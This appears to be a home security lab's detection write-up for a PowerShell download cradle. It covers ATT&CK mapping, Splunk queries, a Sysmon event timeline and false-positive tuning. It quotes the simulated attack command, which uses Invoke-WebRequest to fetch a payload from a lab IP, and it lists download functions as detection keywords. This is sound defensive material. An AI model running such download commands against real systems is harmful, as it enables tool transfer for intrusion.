# DET-004: PowerShell download cradle

| | |
|---|---|
| **MITRE ATT&CK** | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/), [T1059.001 PowerShell](https://attack.mitre.org/techniques/T1059/001/) |
| **Data source** | Sysmon Event ID 1 (process creation) |
| **Triggered by** | Attack #3b: `powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri http://192.168.50.20:8080/payload.txt -OutFile C:\Users\Public\payload.txt"` |
| **Severity** | Medium |

## Why this exists
Defender blocked `certutil` (DET-003) but **allowed** the same download via `Invoke-WebRequest`. Antivirus alone is not enough; the SOC needs its own behavioural detection.

## Logic
PowerShell started with a command line containing common web-download functions. Several spellings are matched, because a rule for only one is easy to evade.

## SPL
```spl
index=sysmon EventCode=1 (Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
    (CommandLine="*Invoke-WebRequest*" OR CommandLine="*iwr *" OR CommandLine="*DownloadString*" OR CommandLine="*DownloadFile*" OR CommandLine="*Net.WebClient*" OR CommandLine="*Start-BitsTransfer*")
| rex field=CommandLine "(?<url>https?://[^\s\"']+)"
| table _time, host, User, ParentImage, url, CommandLine, ProcessGuid
```

## Investigation: the full chain (same ProcessGuid)
```spl
index=sysmon ((EventCode=1 CommandLine="*Invoke-WebRequest*") OR (EventCode=3 DestinationIp="192.168.50.20") OR (EventCode=11 TargetFilename="*payload*"))
| table _time, EventCode, ProcessGuid, Image, CommandLine, DestinationIp, DestinationPort, TargetFilename
| sort _time
```
| Time | Sysmon | Evidence |
|---|---|---|
| 18:39:55 | 1 | `powershell.exe ... Invoke-WebRequest -Uri http://192.168.50.20:8080/payload.txt` |
| 18:40:02 | 11 | File created `C:\Users\Public\payload.txt` |
| 18:40:03 | 3 | Connection to `192.168.50.20:8080` |

All three share `ProcessGuid {6185d734-...-000000000b00}`. Sysmon 3 is timestamped *after* the file write because Sysmon reports network events with a short delay, so event order alone can mislead.

## Tuning / false positives
Admin scripts and software installers legitimately download files. Allowlist known script paths/parents, and prioritise hits where `ParentImage` is an Office app, a browser or `wscript`/`mshta`.
